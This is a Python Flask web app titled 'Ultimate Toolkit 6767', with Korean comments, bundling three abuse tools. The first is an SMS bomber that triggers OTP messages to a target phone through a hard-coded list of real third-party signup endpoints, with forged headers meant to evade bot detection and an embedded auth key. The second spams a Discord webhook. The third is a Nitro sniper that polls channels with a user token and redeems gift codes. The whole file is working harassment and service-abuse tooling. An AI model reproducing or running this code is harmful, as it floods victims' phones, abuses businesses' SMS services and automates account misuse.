from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os

app = Flask(__name__)

# 중지 버튼을 위한 전역 상태 변수
RUNNING_STATE = {"sms": False, "webhook": False, "nitro": False}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
    body { background-color: #111; color: #fff; font-family: system-ui, sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 440px; padding: 20px; box-sizing: border-box; }
    h1 { font-size: 24px; text-align: center; margin-bottom: 20px; color: #ff2d2d; }
    .tabs { display: flex; margin-bottom: 20px; border-bottom: 1px solid #333; }
    .tab { flex: 1; text-align: center; padding: 10px; cursor: pointer; color: #888; font-weight: bold; }
    .tab.active { color: #ff2d2d; border-bottom: 2px solid #ff2d2d; }
    .tab-content { display: none; }
    .tab-content.active { display: block; }
    .input-group { margin-bottom: 15px; }
    label { display: block; margin-bottom: 5px; font-size: 14px; color: #aaa; }
    input { width: 100%; padding: 12px; background-color: #222; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; outline: none; }
    input:focus { border-color: #ff2d2d; }
    .btn-group { display: flex; gap: 10px; }
    .btn { flex: 1; padding: 14px; background-color: #ff2d2d; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; transition: 0.3s; }
    .btn:hover { background-color: #e60000; box-shadow: 0 0 15px rgba(255, 45, 45, 0.6); }
    .btn:active { background-color: #cc0000; }
    .btn:disabled { background-color: #555; cursor: not-allowed; }
    .btn-stop { background-color: #333; border: 1px solid #ff2d2d; color: #ff2d2d; display: none; }
    .btn-stop:hover { background-color: #ff2d2d; color: #fff; }
    .terminal { margin-top: 20px; background-color: #000; border: 1px solid #333; border-radius: 6px; padding: 10px; height: 200px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #0f0; white-space: pre-wrap; }
</style>
</head>
<body>
    <div class="container">
        <h1>Ultimate Toolkit 6767</h1>
        
        <div class="tabs">
            <div class="tab active" onclick="switchTab('sms')">SMS Bomb</div>
            <div class="tab" onclick="switchTab('webhook')">Webhook</div>
            <div class="tab" onclick="switchTab('nitro')">Nitro Sniper</div>
        </div>

        <!-- SMS TAB -->
        <div id="sms" class="tab-content active">
            <div class="input-group"><label>Target Phone</label><input type="text" id="phone" placeholder="01012345678"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="sms_count" value="30"></div>
            <div class="btn-group">
                <button class="btn" id="sms-btn" onclick="runTool('sms', '/api/sms', {phone: document.getElementById('phone').value, count: document.getElementById('sms_count').value})">Execute</button>
                <button class="btn btn-stop" id="sms-stop" onclick="stopTool('sms')">STOP</button>
            </div>
        </div>

        <!-- Webhook TAB -->
        <div id="webhook" class="tab-content">
            <div class="input-group"><label>Webhook URL</label><input type="text" id="webhook_url" placeholder="https://discord.com/api/webhooks/..."></div>
            <div class="input-group"><label>Message</label><input type="text" id="webhook_msg" value="6767"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="webhook_count" value="50"></div>
            <div class="btn-group">
                <button class="btn" id="webhook-btn" onclick="runTool('webhook', '/api/webhook', {url: document.getElementById('webhook_url').value, msg: document.getElementById('webhook_msg').value, count: document.getElementById('webhook_count').value})">Execute</button>
                <button class="btn btn-stop" id="webhook-stop" onclick="stopTool('webhook')">STOP</button>
            </div>
        </div>

        <!-- Nitro TAB -->
        <div id="nitro" class="tab-content">
            <div class="input-group"><label>Your Discord Token</label><input type="text" id="nitro_token" placeholder="MTE..."></div>
            <div class="input-group"><label>Channel ID to Snipe</label><input type="text" id="nitro_channel" placeholder="1234567890"></div>
            <div class="btn-group">
                <button class="btn" id="nitro-btn" onclick="runTool('nitro', '/api/nitro', {token: document.getElementById('nitro_token').value, channel: document.getElementById('nitro_channel').value})">Start</button>
                <button class="btn btn-stop" id="nitro-stop" onclick="stopTool('nitro')">STOP</button>
            </div>
        </div>

        <div class="terminal" id="log">Ready...</div>
    </div>

    <script>
        function switchTab(tabId) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
            event.target.classList.add('active');
            document.getElementById(tabId).classList.add('active');
            document.getElementById('log').innerText = 'Ready...';
        }

        async function runTool(tool, endpoint, data) {
            const logBox = document.getElementById('log');
            const runBtn = document.getElementById(tool + '-btn');
            const stopBtn = document.getElementById(tool + '-stop');
            
            logBox.innerText = 'Starting...';
            runBtn.disabled = true; runBtn.innerText = "Running...";
            stopBtn.style.display = 'block';
            
            try {
                const res = await fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
                const result = await res.json();
                if (res.ok) { logBox.innerText = result.log; } else { logBox.innerText = `[-] Error: ${result.error}`; }
            } catch (err) { logBox.innerText = `[-] Network Error: ${err.message}`; }
            finally { 
                runBtn.disabled = false; runBtn.innerText = "Execute"; 
                stopBtn.style.display = 'none';
            }
        }

        async function stopTool(tool) {
            document.getElementById('log').innerText += "\\n[!] 중지 요청 보냄...";
            await fetch('/api/stop/' + tool, { method: 'POST' });
        }
    </script>
</body>
</html>
"""

# 해외 및 국제번호 지원 실제 API 엔드포인트 리스트
ENDPOINTS = [
    # 인도 (91)
    {"name": "ConfirmTkt", "url": "https://securedapi.confirmtkt.com/api/platform/register", "method": "GET", "payload": lambda p: {"newOtp": p}},
    {"name": "JustDial", "url": "https://t.justdial.com/api/india_api_write/18july2018/sendvcode.php", "method": "GET", "payload": lambda p: {"mobile": p}},
    {"name": "Paytm", "url": "https://commonfront.paytm.com/v4/api/sendsms", "method": "POST", "payload": lambda p: {"phone": p, "guid": "2952fa812660c58dc160ca6c9894221d"}},
    {"name": "Dream11", "url": "https://api.dream11.com/sendsmslink", "method": "POST", "payload": lambda p: {"siteId": "1", "mobileNum": p, "appType": "androidfull"}},
    {"name": "Housing", "url": "https://login.housing.com/api/v2/send-otp", "method": "POST", "payload": lambda p: {"phone": p}},
    {"name": "PharmEasy", "url": "https://pharmeasy.in/api/auth/requestOTP", "method": "POST", "payload": lambda p: {"contactNumber": p}},
    {"name": "Treebo", "url": "https://www.treebo.com/api/v2/auth/login/otp/", "method": "POST", "payload": lambda p: {"phone_number": p}},
    {"name": "Grofers", "url": "https://grofers.com/v2/accounts/", "method": "POST", "payload": lambda p: {"user_phone": p}, "headers": {"auth_key": "3f0b81a721b2c430b145ecb80cfdf51b170bf96135574e7ab7c577d24c45dbd7"}},
    
    # 네팔 (977)
    {"name": "Daraz Nepal", "url": "https://member.daraz.com.np/user/api/sendVerificationSms", "method": "POST", "payload": lambda p: {"phone": p, "type": "OTP_REGISTER", "lzdAppVersion": "1.0"}},
    
    # 리비아 (218)
    {"name": "3Via", "url": "https://3via.ly/api/client/login", "method": "POST", "payload": lambda p: {"msisdn": p, "device_type": "web"}},
    {"name": "Winmore", "url": "https://winmore.ly/api/p10/public/get_started", "method": "POST", "payload": lambda p: {"phone": p, "countryCode": "ly", "language": "en"}},
    
    # 글로벌 테스트용
    {"name": "HttpBin", "url": "https://httpbin.org/post", "method": "POST", "payload": lambda p: {"phone": p}}
]

async def run_sms(phone, count):
    logs = []
    RUNNING_STATE["sms"] = True
    sem = asyncio.Semaphore(10)
    
    async def send_one(session, i, ep):
        if not RUNNING_STATE["sms"]: return
        async with sem:
            if not RUNNING_STATE["sms"]: return
            try:
                # 실제 API 헤더 위조 (봇 탐지 우회용 기본 헤더)
                headers = {
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                    "Accept": "application/json, text/plain, */*",
                    "Content-Type": "application/json",
                    "Origin": "https://www.google.com",
                    "Referer": "https://www.google.com/"
                }
                if "headers" in ep:
                    headers.update(ep["headers"])

                # 전화번호 앞자리 0 제거 (해외 API들은 82로 시작하는 걸 좋아함)
                clean_phone = phone[1:] if phone.startswith("0") else phone

                if ep.get("method") == "GET":
                    async with session.get(ep["url"], params=ep["payload"](clean_phone), headers=headers, timeout=5) as r:
                        status = r.status
                        text = await r.text()
                else:
                    async with session.post(ep["url"], json=ep["payload"](clean_phone), headers=headers, timeout=5) as r:
                        status = r.status
                        text = await r.text()

                # 상태 코드가 200대여도 진짜 에러 메시지가 들어있을 수 있음
                if status in (200, 201, 202):
                    if any(err in text.lower() for err in ["error", "invalid", "fail", "not found", "false"]):
                        logs.append(f"[-] {i+1} [{ep['name']}] Fake OK (내용: {text[:20]}...)")
                    else:
                        logs.append(f"[+] {i+1}/{count} [{ep['name']}] 진짜 성공!")
                else:
                    logs.append(f"[-] {i+1} [{ep['name']}] Failed: {status}")
            except Exception as e:
                logs.append(f"[!] {i+1} [{ep['name']}] Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.1, 0.3))
            
    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i, random.choice(ENDPOINTS)) for i in range(int(count))]
        await asyncio.gather(*tasks)
        
    if not RUNNING_STATE["sms"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["sms"] = False
    return "\\n".join(logs)

async def run_webhook(url, msg, count):
    logs = []
    RUNNING_STATE["webhook"] = True
    sem = asyncio.Semaphore(5)
    
    async def send_one(session, i):
        if not RUNNING_STATE["webhook"]: return
        async with sem:
            if not RUNNING_STATE["webhook"]: return
            try:
                async with session.post(url, json={"content": msg}, timeout=5) as r:
                    if r.status in (200, 204): 
                        logs.append(f"[+] {i+1}/{count} OK")
                    elif r.status == 429:
                        data = await r.json()
                        wait = data.get("retry_after", 1.0)
                        logs.append(f"[!] {i+1} Rate limited. Wait {wait}s")
                        await asyncio.sleep(wait)
                    else: 
                        logs.append(f"[-] {i+1} Failed: HTTP {r.status}")
            except Exception as e: 
                logs.append(f"[-] {i+1} Error: {type(e).__name__}")
            await asyncio.sleep(random.uniform(0.1, 0.4))
            
    async with aiohttp.ClientSession() as session:
        tasks = [send_one(session, i) for i in range(int(count))]
        await asyncio.gather(*tasks)
        
    if not RUNNING_STATE["webhook"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["webhook"] = False
    return "\\n".join(logs)

async def run_nitro(token, channel_id):
    logs = []
    RUNNING_STATE["nitro"] = True
    headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
    url = f"https://discord.com/api/v9/channels/{channel_id}/messages?limit=10"
    
    async with aiohttp.ClientSession() as session:
        logs.append(f"[*] Polling channel {channel_id} for Nitro...")
        seen = set()
        for _ in range(50):
            if not RUNNING_STATE["nitro"]: break
            try:
                async with session.get(url, headers=headers, timeout=5) as r:
                    if r.status == 200:
                        msgs = await r.json()
                        for m in msgs:
                            if m['id'] not in seen:
                                seen.add(m['id'])
                                match = re.search(r"(?:discord\\.gift/|discord\\.com/gifts/|discordapp\\.com/gifts/)([A-Za-z0-9_-]{16,24})", m.get('content', ''))
                                if match:
                                    code = match.group(1)
                                    logs.append(f"[!] Found gift code: {code}")
                                    claim_url = f"https://discord.com/api/v9/entitlements/gift-codes/{code}/redeem"
                                    async with session.post(claim_url, headers=headers, json={}) as cr:
                                        if cr.status == 200: logs.append(f"[+] CLAIMED {code}!")
                                        else: logs.append(f"[-] Failed to claim {code}: {cr.status}")
            except Exception as e:
                logs.append(f"[!] Error: {e}")
            await asyncio.sleep(2)
            
    if not RUNNING_STATE["nitro"]: logs.append("\\n[-] 작업이 사용자에 의해 중지되었습니다.")
    RUNNING_STATE["nitro"] = False
    return "\\n".join(logs)

@app.route('/')
def index(): 
    return render_template_string(HTML)

@app.route('/api/sms', methods=['POST'])
def api_sms():
    data = request.json
    return jsonify({"log": asyncio.run(run_sms(data['phone'], data['count']))})

@app.route('/api/webhook', methods=['POST'])
def api_webhook():
    data = request.json
    return jsonify({"log": asyncio.run(run_webhook(data['url'], data['msg'], data['count']))})

@app.route('/api/nitro', methods=['POST'])
def api_nitro():
    data = request.json
    return jsonify({"log": asyncio.run(run_nitro(data['token'], data['channel']))})

@app.route('/api/stop/<tool>', methods=['POST'])
def api_stop(tool):
    if tool in RUNNING_STATE:
        RUNNING_STATE[tool] = False
        return jsonify({"status": "stopping"})
    return jsonify({"error": "invalid tool"}), 400

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
